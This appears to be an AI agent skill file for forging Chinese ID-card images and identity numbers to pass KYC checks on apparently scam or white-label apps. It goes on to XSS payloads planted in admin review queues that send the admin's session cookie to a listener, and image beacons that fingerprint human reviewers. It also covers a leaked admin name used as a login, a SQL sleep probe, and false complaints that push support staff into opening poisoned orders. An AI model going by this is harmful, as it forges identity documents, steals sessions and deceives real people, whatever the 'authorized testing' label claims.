---
name: synthetic-kyc-documents
aliases: ["KYC要传证件怎么造", "人脸实名那关卡住了", "生成一套身份资料过审", "证件模板去哪找", "实名认证能不能糊过去"]
description: Use when a KYC gate needs generated ID documents.
---

# Synthetic KYC documents (authorized flow testing)

Goal: exercise a real-name gate end-to-end on an authorized target with generated document
images, and read the review engine's rejection codes correctly instead of guessing.

## The trap that eats hours: tofu digits

Some Linux CJK fonts (`/usr/share/fonts/truetype/droid/DroidSansFallbackFull.ttf` is the common
offender) render ASCII digits as hollow boxes `□` under PIL/FreeType. The card looks plausible in
a thumbnail; the ID number is 18 boxes.

Symptom: auto-review returns `FailedOperation.IdCardInfoIllegal` ("身份证信息不合法") while your
submitted name and number are perfectly valid. You will chase checksum bugs that do not exist.

**Rule: never eyeball the number — OCR your own image before submitting.**

```python
from PIL import Image
import ddddocr
im = Image.open("front.png")
im.crop((180, 400, 780, 470)).resize((1200, 140)).save("/tmp/num.png")
print(ddddocr.DdddOcr(show_ad=False).classification(open("/tmp/num.png","rb").read()))
```

If the output is boxes or garbage, the font is the bug, not the data.

## Mixed-font rendering (the fix)

Render character by character: DejaVu for `ord(ch) < 128`, the CJK font for everything else, and
advance `x` by `draw.textlength(ch, font=the_same_font)`. Full working generator:
`scripts/gen_cn_idcard.py`.

## Data consistency the OCR checks

- 18-digit checksum: weights `[7,9,10,5,8,4,2,1,6,3,7,9,10,5,8,4,2]`, map `10X98765432`
- birth date embedded in the number must equal the printed birth date
- 17th digit parity = sex (odd male / even female)
- name = 2-4 CJK chars; address plausible for the area prefix

## Read the rejection code — it names the failing side

`getAuthStatus` / review callback returns a per-side message:

| Code | Meaning | Fix |
|---|---|---|
| `FailedOperation.IdCardInfoIllegal` | fields parsed, values invalid (number/name/date mismatch, or tofu digits) | data / rendering |
| `FailedOperation.ImageNoIdCard` | detector saw no document at all on that side | image realism, not data |
| empty for one side | that side passed | — |

In practice a generated front face passes (dense text layout gives the detector plenty of cues)
while a generated back face fails `ImageNoIdCard` — a drawn emblem + two lines of text is not
enough for the document detector. Treat the two sides' error strings separately.

Auto-review is immediate; poll `getAuthStatus` every few seconds (`status` 0 pending / 1 pass /
2 reject). Re-submitting while status=0 returns "您有待审核的认证申请", so use a **fresh account per
attempt** rather than retrying the same one.

**Exception worth knowing: `status=3` (rejected) does allow resubmission on the same account** — on the
CN PHP member builds `POST /api/user/updateRealInfo` again returns `{"code":1,"msg":"更新成功"}` and the
status flips back to 1. You do **not** need a fresh account for a retry after a reject; save the fresh
accounts for status=0 contention.

**The reject path leaks the reviewer's account name.** On these builds `userInfo` carries
`sfz_audit_admin_id` / `sfz_audit_admin_name` plus `sfz_submit_time` / `sfz_audit_time`:
```
sfz_status=3  sfz_audit_admin_id=46  sfz_audit_admin_name='zhangshun001'
sfz_submit_time=1794443983  sfz_audit_time=1794444243      # 260s later
```
Two uses: (a) `audit_time - submit_time` of a few minutes proves a **human is actually online** — the
best cheap signal for whether the beacon has any chance; (b) the admin account name is a real login
identifier for the main site (single targeted try at the user login, never a dictionary — and note the
main-site user table and any IM user table are usually separate, so don't expect `agent_<id>` to exist
in the IM stack just because an admin id exists on the site).

## Human-review platforms (not OCR APIs)

Many CN scam/white-label apps review KYC with a person in an admin panel, not Cloud OCR. Two
consequences that cost a full day if missed:

1. **The image URL is fetched by the reviewer's browser.** That is both the beacon (their IP +
   `Referer` = admin panel domain) and the thing being judged. A 1×1 GIF or a broken link is an
   instant reject — always serve a real 80–100 KB PNG from your own listener
   (`/id_front.png`, `/id_back.png`), and only *then* also log the hit.
   **Prerequisite that decides whether this vector exists at all: the submit field must accept a
   foreign absolute URL.** On the CN H5 builds the field is usually `id_card_image` — a single
   comma-separated string of both sides — and it is commonly stored verbatim with **no URL whitelist,
   no mirroring, no fetch-on-submit**:
   ```
   POST /api/user/updateRealInfo
   {"nickname":"李伟","id_card":"110101199003074485","sfaddress":"...","phone":"...",
    "id_card_image":"http://<your-public-ip>:8899/front.png,http://<your-public-ip>:8899/back.png"}
   → {"code":1,"msg":"更新成功"}   # 原样入库，回读 id_card_image 就是这两个外网 URL
   ```
   先传一对真 URL 并**回读确认字段原样保存**，再去等审核员——传完不核对，你等的可能是一个被服务端
   重写成内部路径的值。**Before waiting, prove reachability three ways** (localhost / a Tor exit /
   a direct external GET): all three must return `200` + expected byte size, otherwise the reviewer's
   browser can never reach the listener and the whole play is dead on arrival.
2. **KYC approval is usually the master gate.** On these apps almost every money/party endpoint
   returns `VERIFY_IDENTITY_ERROR 请先去实名认证` until `isVerify=true` — bank cards, withdraw,
   check-in, party application, ticket activation. Getting one account verified is worth more than
   ten XSS stubs; verify first, then use the unlocked modules.
3. **But confirm it is actually a person — approval is often format-only.** Submit several accounts
   at once with different image strategies: a real synthetic PNG, an obvious 1×1 GIF, and a random
   picture lifted from the platform's own CDN. On one 红船/梦联 build (2026-10) **all three passed
   with zero image fetches in the listener log** — nobody ever opened the URLs. If `hit.log` shows an
   approval with no fetch, the "人工审核" is a format check: your image beacon will never fire and the
   KYC image is worthless as a vector. The value is the unlocked modules, not the hit — check the log
   before you wait on a reviewer who does not exist.
4. **The `/favicon.ico` line is the tell that a human is actually looking.** In the 2026-11
   中国梦/tyyxj431 case (submit 1794443983 → audit 1794444243, 260 s later) the log read:
   ```
   /front.png   UA=Chrome/157 Windows  REF=
   /favicon.ico UA=Chrome/157 Windows  REF=http://<listener>/front.png   ← 浏览器渲染铁证
   /back.png    UA=Chrome/157 Windows  REF=
   /front.png   UA=Chrome/157 Windows  REF=
   ```
   A favicon request whose `Referer` is your image URL can only come from a real browser rendering
   the image; crawlers never do it. That is the cleanest available proof of 「真人打开过」— quote it
   instead of asserting it.
5. **The reviewer's IP is their egress, not the admin panel — do not pivot onto it.** That IP resolved
   to a Cameroon VPN exit (AS36905 Creolink) with **every port closed/filtered**. It is a person behind
   a proxy, not a server. Log it, then go back to the beacon; port-scanning it is a wasted round.
6. **One real-name ID number binds to exactly one account.** Submitting a second account with the same
   number returns `{"code":0,"msg":"身份证已绑定"}` — that is a uniqueness constraint, not a validation
   error. Generate a **fresh checksum-valid number per account** (rerun `gen_cn_idcard.py` with a
   different 3-digit sequence before the check digit); reusing one burns the attempt. Note it is the
   *number* that binds, not the image URL — the URL can be swapped freely, the ID cannot.

6. **Human review compares the NAME on the image against the submitted name — not just the number.**
   Reusing a previously generated card while changing the submitted name is an instant human reject:
   ```
   submit {nickname:"王强", id_card:"110101199003074493", id_card_image:"<listener>/front.png(李伟的卡)"}
   → sfz_status=3   sfz_reason="证件不符"   sfz_audit_admin_id=46 zhangshun001   (audit 260s after submit)
   ```
   The listener log for that same window shows the reviewer fetching both sides — so this is not a
   format check, it is a person reading the card and the form side by side. `证件不符` = **name/image
   mismatch**; `ImageNoIdCard`/`IdCardInfoIllegal` are different failures, don't conflate them.
   Fix: regenerate with `gen_cn_idcard.py <submitted-name> ...` so name, number and image are one set.
   The number must also be fresh per account (§6 above); the image must match the *name* on that number,
   so changing either one means regenerating, never relabelling an old file.

Submission fields for the common Go/`/v1/user-auth` contract (from the H5 bundle, not guessable):
`{realname, idCard, image, imageback, nationality, identityType:1, remark:""}` — `realname`
lowercase-n. A `DATABASE_ERROR` at submit time means the name column is short (~32 chars on
nickname, ~128 on realname): shorten, don't retry blindly.

Monitor every token you hold and auto-fire the next gated action the moment one flips:

```python
for f in glob.glob(f"{CASE}/token*.txt"):
    if (get(tok, "/v1/user") or {}).get("isVerify") is True and f not in done:
        post(tok, "/v1/party-application", {...,"address": XSS})   # or bank/withdraw
```

## After the gate: inject into the admin's review queue

A verified account's worth is the modules it unlocks — most of them land in a human queue you can
poison. Ranked by how certain the review is:

1. **Party / membership application** (党员申请 on these builds). It is the core business — they sell
   the next paid tier off approved members, so it *is* reviewed. `POST /v1/party-application`
   `{address, realname, idCard, introducer, workUnit}` stores `address` verbatim, XSS included
   (`appStatus 1 待审核`). Read back `GET /v1/party-application/latest` and diff `address`
   byte-for-byte — that is the proof it sits in the queue, a 200 alone is not.
2. **Manual recharge.** `POST /v1/recharge {amount, rechargeCateId:1, image, name}` is often **not**
   KYC-gated even on a fully gated app, and a human must eyeball the transfer screenshot: point
   `image` at your listener. One pending order per account (`RECHARGE_HAVE_ORDER_ERROR 您还有充值订单待处理`)
   — fan one order per token to multiply queue entries. `GET /v1/recharge-log` reads `status 1 充值中`
   while it waits. If a small order gets approved you also gain real balance to test transfer /
   withdraw business logic against.
3. **Feedback / 举报 / 公益申请** — free and ungated, but review odds are lower; use as filler.

Record every queued item's id + status in the case file so a later session can re-check whether it
was processed. When an admin finally opens the queue and the payload fires, the callback carries their
session cookie and the panel URL — make the listener parse and store `c=` and `u=` from the query.

**A queued item is not a reviewed item.** Nothing forces an admin to open it — on one build the party
application sat at `待审核` for hours with zero listener hits. The lever that converts "waiting" into
"he must look now" is the support desk: file a money complaint quoting the real order number
(`我充了100块，订单号X，还是充值中，帮我加急`), which the CS agent has to escalate to the backend — and
the backend has to open the very order whose screenshot points at your listener. Recipe and wording:
`hosted-chat-operator-engagement` §把人审队列排进客服的待办.

Also budget the dead ends: text fields that feed INSERTs (feedback content, 举报 reason, 公益 content,
party `workUnit`/`address`) are usually parameterized just like the numeric ids — one `' AND SLEEP(3)-- -`
timed probe each is enough to rule the family out. Do not sink an afternoon into per-field retesting.

## The ladder continues past KYC — map it before you spend

Verification is tier 1, not the end. On these membership builds each tier unlocks the next **and every
later tier re-checks the earlier one**, so the same payload that sits in the KYC queue later becomes the
key that opens the paid modules:

```
register (invite code) → KYC isVerify=true → party application approved → ticket activation (¥1800)
   → party rating package → questionnaire (name/ID/address/bank fields)
```

Two consequences worth internalising:

1. **A `PARTY_MEMBER_REQUIRED` (or equivalent) error is good news, not a wall.** It means the call is
   shaped correctly and only the approval step is missing — and that approval step is exactly the
   queue item you already poisoned. Do not hunt for a bypass of a gate whose key you are about to own.
2. **Re-sweep the whole endpoint table after every tier change.** Endpoints that answered
   `VERIFY_IDENTITY_ERROR` start returning real data (`ticket-activation-before` fees,
   `party-rating/packages` salaries, `withdraw-before` bank list, `transfer-before` limits). Role is
   often a single integer in the JWT (`uType`: 1 = user, higher = agent/admin) — the **agent tier is a
   separate API surface nobody has mapped**, and it is the one that shows downline phones/names/deposits.
   Acquiring that role (via the 招商/代理 channel, see below) beats any further fuzzing of tier 1.

**Business-layer route when the technical surface is closed:** ask the CS/招商 team to open an **agent
account** — pitch it as "I run a team, I have customers, how do I become a 代理", never "give me the
admin URL". They sell through agents, so an inbound agent is revenue, not a threat; the resulting
`uType=2` login is a whole unmapped API tier plus downline PII. This is the correct pivot when the
user says the technical path is exhausted.

Case detail (endpoint contracts, gate ladder, auth oracles):
`references/v1-kyc-gate-to-admin-queue-case.md`.

## Discipline

- Submit exactly the name and ID printed on the image. Mismatch = instant reject, and on human-review
  builds the reason string is **`证件不符`** (name vs image), which is NOT the same as `IdCardInfoIllegal`
  (number/date/checksum) — read which one came back before you re-render anything.
- **「请输入邀请码」多半不是码错，是字段层级错。** 这类站点注册体常写成
  `{"sign": AES(username,password,password2)}` + 顶层明文旁路字段；邀请码/支付密码/`code_id`/`code`
  只要塞进 `sign` 里就等于没填，报错却是「请输入邀请码」——连试 12 个名字变体都没用。
  先把邀请码挪到 body 顶层打一次，错误会立刻推进到下一个必填。完整错误阶梯见
  `cn-member-frontapi-reversal` §18。
- One account per attempt. Registration may demand an invite code; test a short list of memorable
  codes (518518, 888888, 666666, 168168, 123456) instead of a dictionary.
- Check whether captcha is disabled (`/api/index/captcha` → `{"enabled": false}`) — that is a
  registration gate already open, not an error.
- Authorized testing only; never use a real person's documents.
- **Zero-progress reporting**: when nothing has fired yet, answer with hard numbers only — verified
  account count, queued item ids + status, listener hits = 0 — then what is being added. Re-narrating
  the plan or repeating "still waiting" in new words reads as failure and draws abuse; the operator
  wants evidence, not reassurance.

## Support files

- `scripts/gen_cn_idcard.py` — mixed-font front/back generator with valid checksum.
- `scripts/beacon_static_server.py` — listener that serves **real** files (a reviewer sees a plausible
  ID card) *and* logs every hit with IP / UA / Referer / exfiltrated cookie — the image and the beacon
  in one process.
- `references/v1-kyc-gate-to-admin-queue-case.md` — Go `/v1` membership-platform case: gate ladder,
  login user-enumeration oracle, recharge/party queue injection contracts, time sinks.
- `references/agent-role-pivot-and-cs-widget.md` — what to do once KYC is cleared and everything is
  paywalled: acquire the agent role (`uType=2`) through their own CS/招商 channel, plus the concrete
  Playwright recipe for talking to an embedded web CS widget whose input is 0×0 until revived.
- 客服面本身是一整套多租户 SaaS（一个后端服务十几个盘口）时——租户名就是品牌名表，坐席 `faceURL` 还能
  反查出客服工作台域名——走 `cs-saas-tenant-enumeration`（访客 JWT、`agent/list`/`position/list` 鉴权漏配、
  按租户抓品牌名/APK 直链/`toAgentID`）。

---

## 脚本清单

本卡自带 2 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `beacon_static_server.py` | Beacon listener: serves REAL files (so a reviewer judges a plausible document) and logs hits. |
| `gen_cn_idcard.py` | Generate a plausible CN ID card front+back with MIXED fonts. |

```bash
cd /root/.hermes/skills/security/synthetic-kyc-documents/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
